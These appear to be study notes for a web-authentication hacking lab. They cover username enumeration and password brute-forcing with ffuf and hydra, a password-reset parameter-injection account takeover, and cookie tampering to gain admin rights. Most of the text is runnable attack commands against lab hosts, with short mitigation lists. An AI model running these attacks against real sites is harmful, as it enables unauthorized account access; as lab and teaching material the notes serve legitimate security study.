# 🏛 **1. Username Enumeration via Web Forms**

A crucial step in identifying **authentication vulnerabilities** is **username enumeration**—finding **valid usernames** that exist in a system. This information can be used for **brute-force attacks**, **credential stuffing**, and other **password attacks**.

---

## **📌 1.1 Why Enumerate Usernames?**

✔ **Find Existing Accounts** → Helps identify **active users**.  
✔ **Use for Password Attacks** → Once valid usernames are known, **brute-force attacks** become more effective.  
✔ **Leverage Web Application Error Messages** → Misconfigured authentication flows **leak information** about user existence.

🚨 **Key Takeaway:** **Some web applications reveal whether a username exists based on error messages.**

---

## **🔍 1.2 Username Enumeration via Signup Pages**

1️⃣ **Visit the Signup Page**

```bash
http://MACHINE_IP/customers/signup
```

2️⃣ **Try Registering a Common Username (`admin`)**

- If the response says `"An account with this username already exists."` → **Username exists!**
- If the response says `"Signup successful"` → **Username does not exist.**

---

## **🛠 1.3 Automating Username Enumeration with FFUF**

✔ **Use FFUF to Identify Valid Usernames**

```bash
ffuf -w /usr/share/wordlists/SecLists/Usernames/Names/names.txt -X POST -d "username=FUZZ&email=x&password=x&cpassword=x" -H "Content-Type: application/x-www-form-urlencoded" -u http://MACHINE_IP/customers/signup -mr "username already exists"
```

✔ **Explanation of Arguments:**

|**Flag**|**Description**|
|---|---|
|`-w`|Path to the **wordlist** containing common usernames.|
|`-X POST`|Specifies **POST request** (default is GET).|
|`-d`|**Form data** sent in the request, replacing `FUZZ` with usernames from the wordlist.|
|`-H "Content-Type: application/x-www-form-urlencoded"`|**Sets the header** to inform the server it's handling form data.|
|`-u`|Target **URL for the signup form**.|
|`-mr "username already exists"`|**Match response message** to filter **valid usernames**.|

✔ **Example Output:**

```
[Status: 200] Username Found: john
[Status: 200] Username Found: admin
[Status: 200] Username Found: michael
```

🚨 **Key Takeaway:** **Filtering responses for specific error messages helps identify valid usernames.**

---

## **🛠 1.4 Storing Found Usernames for Later Attacks**

✔ **Save Discovered Usernames for Future Use**

```bash
ffuf -w /usr/share/wordlists/SecLists/Usernames/Names/names.txt -X POST -d "username=FUZZ&email=x&password=x&cpassword=x" -H "Content-Type: application/x-www-form-urlencoded" -u http://MACHINE_IP/customers/signup -mr "username already exists" | tee valid_usernames.txt
```

✔ **Manually Save Found Usernames:**

```bash
nano valid_usernames.txt
```

```
admin
john
michael
testuser
```

🚨 **Key Takeaway:** **Store found usernames for use in future authentication attacks (e.g., password brute-forcing).**

---

## **📌 Summary**

✅ **Username enumeration helps attackers identify valid user accounts.**  
✅ **Web applications often leak usernames via error messages in signup/login forms.**  
✅ **Automating enumeration with `ffuf` speeds up the process and improves accuracy.**  
✅ **Saving discovered usernames allows for further attacks like password brute-forcing.**

🚀 **Next Steps**: Use **the valid usernames for password brute-force attacks!**

---
# 🏛 **2. Brute-Force Attack on Login Page**

A **brute-force attack** systematically tries **multiple usernames and passwords** to **gain unauthorized access** to a web application. Since we previously enumerated **valid usernames**, we now attempt **password brute-forcing** using **common credentials**.

---

## **📌 2.1 Why Perform a Brute-Force Attack?**

✔ **Test for Weak Password Policies** → Some users use **easily guessable passwords**.  
✔ **Identify Accounts with Default Credentials** → Some applications have **default logins** that were never changed.  
✔ **Simulate Real-World Attacks** → Understand how an attacker could **compromise authentication mechanisms**.

🚨 **Key Takeaway:** **Brute-force attacks expose weak passwords and misconfigured authentication systems.**

---

## **🔍 2.2 Brute-Forcing Login Credentials with FFUF**

✔ **Command to Run Brute-Force Attack:**

```bash
ffuf -w valid_usernames.txt:W1,/usr/share/wordlists/SecLists/Passwords/Common-Credentials/10-million-password-list-top-100.txt:W2 -X POST -d "username=W1&password=W2" -H "Content-Type: application/x-www-form-urlencoded" -u http://10.10.122.20/customers/login -fc 200
```

✔ **Explanation of Arguments:**

|**Flag**|**Description**|
|---|---|
|`-w valid_usernames.txt:W1`|**Wordlist for usernames**, mapped to `W1`.|
|`-w .../10-million-password-list-top-100.txt:W2`|**Wordlist for passwords**, mapped to `W2`.|
|`-X POST`|Specifies **POST request** method.|
|`-d "username=W1&password=W2"`|**Form data** where `W1` and `W2` are substituted with wordlist values.|
|`-H "Content-Type: application/x-www-form-urlencoded"`|**Sets header** for form submission.|
|`-u http://10.10.122.20/customers/login`|**Target login page**.|
|`-fc 200`|**Filter out responses** with HTTP status `200` (failed logins).|

✔ **Example Output (Successful Login Found):**

```
[Status: 302] Username: admin | Password: password123
[Status: 302] Username: michael | Password: letmein
```

🚨 **Key Takeaway:** **If the response returns `302 Found`, it indicates a successful login (redirect to user dashboard).**

---

## **🕵️ 2.3 Cleaning Up the Username File**

✔ **Ensure `valid_usernames.txt` Contains Only Usernames**

```bash
cat valid_usernames.txt
```

```
admin
michael
john
testuser
```

✔ **Manually Clean the File If Necessary**

```bash
nano valid_usernames.txt
```

✔ **Verify the File Format Before Running FFUF**

```bash
cat -A valid_usernames.txt  # Check for unwanted characters
```

🚨 **Key Takeaway:** **Ensure the file contains only usernames without extra spaces or formatting issues.**

---

## **🛠 2.4 Alternative Tools for Password Brute-Forcing**

|**Tool**|**Command Example**|**Use Case**|
|---|---|---|
|**`hydra`**|`hydra -L valid_usernames.txt -P 10-million-password-list-top-100.txt http-post-form "/customers/login:username=^USER^&password=^PASS^:F=Invalid"`|Fast brute-forcing of web forms.|
|**`wfuzz`**|`wfuzz -w valid_usernames.txt -w passwords.txt -d "username=FUZZ1&password=FUZZ2" --hc 200 http://10.10.122.20/customers/login`|Alternative to FFUF for web-based brute-forcing.|
|**`medusa`**|`medusa -h 10.10.122.20 -U valid_usernames.txt -P passwords.txt -M web-form`|Supports multiple authentication methods.|

🚨 **Key Takeaway:** **Using multiple tools improves the chances of successful brute-forcing.**

---

## **🛠 2.5 Mitigating Brute-Force Attacks**

✔ **Implement Account Lockouts** → Block login attempts **after repeated failures**.  
✔ **Enforce Strong Password Policies** → Require **complex passwords** & **multi-factor authentication**.  
✔ **Monitor Login Attempts** → Detect unusual activity **via logs & alerts**.

🚀 **Next Steps**: **Use the discovered credentials to access the target system and escalate privileges!**

---
# 🏛 **3. Exploiting Logic Flaws in Authentication**  

**Logic flaws** occur when an application **fails to properly enforce authentication and authorization rules**, allowing attackers to **bypass security mechanisms**. These flaws **exist in the application’s logic**, rather than being traditional vulnerabilities like SQL injection or XSS.

---

## **📌 3.1 Why Do Logic Flaws Matter?**  

✔ **Bypass Authentication** → Gain access to accounts without valid credentials.  
✔ **Exploit Flawed Workflows** → Trick applications into performing unintended actions.  
✔ **Impact Confidentiality & Integrity** → Modify or retrieve sensitive data by **manipulating request flows**.  

🚨 **Key Takeaway:** **Logic flaws occur when an application executes actions based on flawed conditions, allowing unintended access or privilege escalation.**

---

## **🔍 3.2 Understanding the Logic Flaw in Password Resets**  

### **Scenario: Password Reset Flow Bypass**  

1️⃣ **Step 1 - Normal Password Reset Request**  
   - The application requests an **email** to initiate a password reset.  
   - If the email exists, it moves to the **username verification step**.  
   - A reset link is sent to the **registered email address**.

2️⃣ **Step 2 - Manipulating the Password Reset Request**  
   - The **email is passed via a GET parameter** (`?email=user@example.com`).  
   - The **username is submitted via a POST request** (`username=user`).  
   - The application **incorrectly prioritizes POST data over GET parameters** using `$_REQUEST`.  
   - **An attacker injects a second email parameter into the POST request**, controlling where the reset link is sent.

---

## **🛠 3.3 Exploiting the Password Reset Logic Flaw**  

✔ **Step 1 - Normal Password Reset Request via cURL:**  
   ```bash
   curl 'http://10.10.122.20/customers/reset?email=robert%40acmeitsupport.thm' -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=robert'
   ```
✔ **Expected Behavior:**  
   - The application **verifies that Robert exists**.  
   - The password reset email is **sent to robert@acmeitsupport.thm**.

✔ **Step 2 - Injecting a New Email Address via POST Data:**  
   ```bash
   curl 'http://10.10.122.20/customers/reset?email=robert%40acmeitsupport.thm' -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=robert&email=attacker@hacker.com'
   ```
✔ **Exploited Behavior:**  
   - The application **retrieves Robert’s account from the GET parameter**.  
   - However, **it sends the password reset email to `attacker@hacker.com` (injected via POST)**.  
   - **The attacker now receives a login link for Robert’s account.**

🚨 **Key Takeaway:** **Since `$_REQUEST` prioritizes POST data over GET parameters, an attacker can override the email recipient.**

---

## **🛠 3.4 Redirecting the Password Reset to an Attacker-Controlled Address**  

✔ **Step 1 - Register an Account on the Acme IT Support Portal**  
   - Register a **new account** on the Acme IT customer portal.  
   - This assigns an **email address** in the format `{username}@customer.acmeitsupport.thm`.

✔ **Step 2 - Send the Password Reset to the Attack Account:**  
   ```bash
   curl 'http://10.10.122.20/customers/reset?email=robert@acmeitsupport.thm' -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=robert&email={username}@customer.acmeitsupport.thm'
   ```
✔ **Step 3 - Retrieve the Password Reset Ticket from Your Account**  
   - **Log into your attacker account**.  
   - Check your **support tickets** for a reset link.  
   - **Use the reset link to log in as Robert**.  

🚨 **Key Takeaway:** **By redirecting the password reset request to your controlled email, you gain access to another user’s account.**

---

## **📌 3.5 Preventing Logic Flaws in Authentication**  

✔ **Use Strict Parameter Validation** → Ensure that **only server-side stored email addresses** are used.  
✔ **Avoid Mixing GET & POST Data** → `$_REQUEST` prioritization **can be abused**; use `$_POST` explicitly.  
✔ **Implement Multi-Factor Authentication (MFA)** → A second layer (e.g., SMS or email confirmation) **prevents takeover**.  
✔ **Rate-Limit Password Resets** → Prevent **automated abuse** by **limiting the number of reset attempts**.  
✔ **Log & Monitor Password Reset Requests** → Detect anomalies **like multiple reset requests from different IPs**.  

🚀 **Next Steps**: **Investigate other authentication workflows for similar logic flaws!**

---
# 🏛 **4. Exploiting Cookie Manipulation for Unauthorized Access**

Cookies are small pieces of **data stored in the browser** by a web server to **track sessions, authentication, and user preferences**. Attackers can **modify or decode cookies** to **escalate privileges, hijack sessions, or bypass authentication mechanisms**.

---

## **📌 4.1 Why Attack Cookies?**

✔ **Bypass Authentication** → Modify session cookies to gain access.  
✔ **Privilege Escalation** → Change user role from **normal user** to **admin**.  
✔ **Hijack Sessions** → If session IDs are predictable, attackers can **reuse active sessions**.

🚨 **Key Takeaway:** **Poorly protected cookies can be exploited to gain unauthorized access.**

---

## **🔍 4.2 Manipulating Plaintext Cookies**

Some web applications **store user roles directly in cookies** as **plaintext**, allowing easy privilege escalation.

### **Example of a Plaintext Cookie:**

```bash
Set-Cookie: logged_in=true; Max-Age=3600; Path=/
Set-Cookie: admin=false; Max-Age=3600; Path=/
```

✔ **Modifying Cookies to Gain Admin Access**

```bash
curl -H "Cookie: logged_in=true; admin=true" http://10.10.122.20/cookie-test
```

✔ **Expected Output:**

```
Logged In As An Admin
```

🚨 **Key Takeaway:** **If user roles are stored in plaintext cookies, they can be directly modified to escalate privileges.**

---

## **🛠 4.3 Identifying and Cracking Hashed Cookies**

Some applications use **hashing** to obfuscate cookie values, but **precomputed hash databases** like **CrackStation** can help reverse them.

✔ **Example of Hashed Cookies:**

```
Set-Cookie: session=6b86b273ff34fce19d6b804eff5a3f5747ada4eaa22f1d49c01e52ddb7875b4b; Path=/
```

✔ **Using CrackStation to Identify the Hash:**

- Visit [CrackStation](https://crackstation.net/)
- Enter the hash `6b86b273ff34fce19d6b804eff5a3f5747ada4eaa22f1d49c01e52ddb7875b4b`
- **Result:** `1` (password found in the database)

🚨 **Key Takeaway:** **If a web app uses weak hashing methods (e.g., MD5, SHA1), attackers can reverse them using online lookup tools.**

---

## **🔍 4.4 Modifying Encoded Cookies (Base64, URL Encoding, etc.)**

Some applications store **JSON-like session data** in cookies **encoded in Base64**.

✔ **Example of a Base64 Encoded Cookie:**

```
Set-Cookie: session=eyJpZCI6MSwiYWRtaW4iOmZhbHNlfQ==; Max-Age=3600; Path=/
```

✔ **Decoding the Cookie Using Base64:**

```bash
echo "eyJpZCI6MSwiYWRtaW4iOmZhbHNlfQ==" | base64 -d
```

✔ **Decoded Output:**

```json
{"id":1,"admin": false}
```

✔ **Modifying the Cookie and Encoding it Back:**

```bash
echo '{"id":1,"admin": true}' | base64
```

✔ **Modified Cookie:**

```
eyJpZCI6MSwiYWRtaW4iOnRydWV9
```

✔ **Using the Modified Cookie in a Request:**

```bash
curl -H "Cookie: session=eyJpZCI6MSwiYWRtaW4iOnRydWV9" http://10.10.122.20/cookie-test
```

✔ **Expected Output:**

```
Logged In As An Admin
```

🚨 **Key Takeaway:** **Base64-encoded cookies can be easily decoded, modified, and re-encoded to escalate privileges.**

---

## **🛠 4.5 Tools for Cookie Manipulation**

|**Tool**|**Command Example**|**Use Case**|
|---|---|---|
|`base64`|`echo "data"|base64`|
|`burpsuite`|Modify cookies in **HTTP requests**|Intercept & modify cookies in real-time.|
|`crackstation`|Lookup hash values online|Reverse **MD5, SHA1, SHA256 hashes**.|

🚨 **Key Takeaway:** **Use tools like `base64`, `burpsuite`, and `crackstation` to analyze and modify cookies.**

---

## **📌 4.6 Preventing Cookie-Based Attacks**

✔ **Use Secure Cookie Flags** → Set `Secure`, `HttpOnly`, and `SameSite` attributes.  
✔ **Avoid Storing Privileges in Cookies** → Use **session IDs** stored on the **server-side** instead.  
✔ **Encrypt Cookie Data Instead of Encoding** → Base64 encoding is **not** encryption.  
✔ **Use Strong Hashing Algorithms** → Avoid **MD5, SHA1**; use **bcrypt or Argon2**.

🚀 **Next Steps**: **Analyze real-world applications for weak cookie implementations!**